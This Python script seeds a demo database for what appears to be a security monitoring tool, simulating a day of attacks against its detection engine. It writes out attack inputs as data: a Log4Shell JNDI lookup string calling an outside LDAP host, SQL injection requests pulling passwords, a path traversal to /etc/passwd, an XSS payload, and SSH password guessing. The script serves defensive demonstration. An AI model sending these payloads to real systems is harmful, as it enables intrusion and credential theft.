"""Fill an empty Trident with a day of sample data, for demos and screenshots.

The attacks are made up, but they go through the real detection engine, so what
the dashboard shows is what Trident really does with them. All addresses come
from ranges that are reserved for documentation.

    DATA_DIR=demo-data python tools/demo_data.py
    DATA_DIR=demo-data python app.py
"""

from __future__ import annotations

import random
import sys
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import audit  # noqa: E402
from config_manager import Settings  # noqa: E402
from database import (  # noqa: E402
    BlockedAddress,
    Incident,
    IncidentAction,
    Scan,
    User,
)
from ids import Event  # noqa: E402
from sqlalchemy import func, select  # noqa: E402
from trident import Trident  # noqa: E402

PASSWORD = "Sample-harbour-lights-1"
CHROME = "Mozilla/5.0 (X11; Linux x86_64) Chrome/143.0.0.0"


class Story:
    """Lets things happen in the past, in the right order."""

    def __init__(self, engine: Trident, now: datetime):
        self.engine, self.now = engine, now
        self._plan: list[tuple] = []

    def at(self, hours_ago: float, work) -> None:
        """Plan something for ``hours_ago``."""
        self._plan.append((-hours_ago, len(self._plan), work))

    def tell(self) -> None:
        """Let everything happen, oldest first."""
        for start, _, work in sorted(self._plan, key=lambda item: item[:2]):
            self._happen(-start, work)

    def _happen(self, hours_ago: float, work) -> None:
        """Run ``work`` and date everything it wrote ``hours_ago``."""
        moment = self.now - timedelta(hours=hours_ago)
        with self.engine.db.session() as session:
            known = {
                model: session.scalar(select(func.max(model.id))) or 0
                for model in (Incident, IncidentAction, Scan)
            }
        audit.utcnow = lambda: moment
        work(moment)
        with self.engine.db.session() as session:
            touched = set()
            for row in session.scalars(
                select(IncidentAction).where(IncidentAction.id > known[IncidentAction])
            ):
                row.at = moment + timedelta(seconds=row.id % 3)
                touched.add(row.incident_id)
            for row in session.scalars(select(Incident)):
                if row.id > known[Incident]:
                    row.opened_at = row.updated_at = moment
                elif row.id in touched or row.updated_at > self.now:
                    row.updated_at = moment
                if row.closed_at and row.closed_at > self.now:
                    row.closed_at = moment
            for row in session.scalars(
                select(BlockedAddress).where(BlockedAddress.created_at > self.now)
            ):
                length = (row.expires_at or moment) - row.created_at
                row.created_at = moment
                row.expires_at = self.now + max(length, timedelta(minutes=40))
            for row in session.scalars(select(Scan).where(Scan.id > known[Scan])):
                row.started_at = moment

    def web(self, hours_ago: float, address: str, request: str, agent=CHROME) -> None:
        """Receive one web request."""
        self.at(
            hours_ago,
            lambda moment: self.engine.report(
                Event("http", f"{request} HTTP/1.1 {agent}", address, at=moment)
            ),
        )

    def sign_in(self, hours_ago, address, user, success=False) -> None:
        """Receive one SSH sign-in."""
        result = "Accepted" if success else "Failed"
        fields = {"outcome": "success" if success else "failure", "user": user}
        self.at(
            hours_ago,
            lambda moment: self.engine.report(
                Event(
                    "auth",
                    f"sshd[2211]: {result} password for {user} from {address} port 50122",
                    address,
                    fields,
                    moment,
                )
            ),
        )


def fill(engine: Trident) -> None:
    """Write the sample day."""
    dice = random.Random(11)  # The same day every time.
    now = datetime.now(timezone.utc)
    story = Story(engine, now)
    accounts = engine.accounts

    def people(_moment):
        accounts.create("marina", PASSWORD, "admin", "marina@harbour.example")
        accounts.create(
            "anika", PASSWORD, "admin", "anika@harbour.example", actor="marina"
        )
        accounts.create(
            "theo", PASSWORD, "user", "theo@harbour.example", actor="marina"
        )

    story.at(700, people)

    def rules(_moment):
        for rule, note in (
            ("ALLOW tcp 443", "Website"),
            ("ALLOW tcp 80", "Redirects to HTTPS"),
            ("ALLOW tcp 22 from 192.168.20.0/24", "SSH from the office"),
            ("DENY tcp 3306", "Database stays private"),
        ):
            engine.add_firewall_rule(rule, note, "marina", "192.168.20.14")
        engine.intel.add("harbour-invoice.example", "Phishing email of 28 December")
        engine.intel.add("198.51.100.0/28", "Sends us spam")

    story.at(696, rules)

    # Background noise: robots looking for forgotten files.
    for _ in range(19):
        path = dice.choice(["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/"])
        address = f"192.0.2.{dice.randint(10, 250)}"
        story.web(dice.uniform(0.4, 23.6), address, f"GET {path}", "curl/8.5.0")
    for hours, address in (
        (21.4, "192.0.2.61"),
        (13.1, "192.0.2.201"),
        (4.4, "192.0.2.17"),
    ):
        story.web(hours, address, "GET /", "Mozilla/5.0 zgrab/0.x")

    story.web(18.9, "198.51.100.200", "GET /", "${jndi:ldap://198.51.100.200:1389/a}")
    for step in range(11):
        story.web(
            9.3 - step * 0.01,
            "203.0.113.23",
            f"GET /products?id=17%27%20UNION%20SELECT%20{step},password%20FROM%20users--",
            "sqlmap/1.9.11",
        )
    story.web(15.2, "203.0.113.88", "GET /download?file=../../../../etc/passwd")
    story.web(11.7, "203.0.113.150", "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E")
    for port in range(20, 45):
        story.at(
            6.6,
            lambda moment, port=port: engine.report(
                Event(
                    "network",
                    f"203.0.113.9 opened a connection to 192.168.20.5 port {port}",
                    "203.0.113.9",
                    {"kind": "connection_attempt", "dst_port": port},
                    moment,
                )
            ),
        )

    # The one that matters: a password was guessed, and it worked.
    for step, user in enumerate(
        ["root", "admin", "backup", "backup", "backup", "backup"]
    ):
        story.sign_in(1.9 - step * 0.004, "203.0.113.140", user)
    story.sign_in(1.72, "203.0.113.140", "backup", success=True)

    def find(title: str) -> int:
        with engine.db.session() as session:
            return session.scalar(select(Incident.id).where(Incident.title == title))

    def handle(hours_ago: float, title: str, actor: str, note: str = "", **change):
        def work(_moment):
            number = find(title)
            if change:
                engine.incidents.update(number, actor, **change)
            if note:
                engine.incidents.add_note(number, note, actor)

        story.at(hours_ago, work)

    handle(18.2, "Log4Shell attempt", "anika", assignee="anika")
    handle(
        18.1,
        "Log4Shell attempt",
        "anika",
        "We run no Java on this machine, so there is nothing to patch.",
    )
    handle(18.0, "Log4Shell attempt", "anika", status="resolved")
    handle(14.9, "Path traversal attempt", "theo", status="resolved", assignee="theo")
    handle(
        8.8, "SQL injection attempt", "theo", status="investigating", assignee="theo"
    )
    handle(
        8.1,
        "SQL injection attempt",
        "theo",
        "The product page uses parameterised queries. Checking the old search page too.",
    )
    handle(6.2, "Port scan", "anika", status="contained")
    story.tell()

    # A quiet machine with a little traffic.
    received = 180_000.0
    for step in range(60):
        received = max(20_000, received * dice.uniform(0.75, 1.32))
        engine.monitor.history.append(
            {
                "at": time.time() - (60 - step) * 15,
                "cpu": max(
                    3, min(64, 18 + dice.gauss(0, 6) + (22 if 38 < step < 46 else 0))
                ),
                "memory": 46 + dice.gauss(0, 0.7),
                "disk": 38.0,
                "sent_per_second": received / 6,
                "received_per_second": received,
            }
        )


def main() -> int:
    """Fill the database in DATA_DIR."""
    engine = Trident(Settings.from_env())
    with engine.db.session() as session:
        if session.scalar(select(func.count(User.id))):
            print("This Trident already has accounts, so nothing was added.")
            return 1
    fill(engine)
    print(f"Sample data added. Sign in as marina with {PASSWORD}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
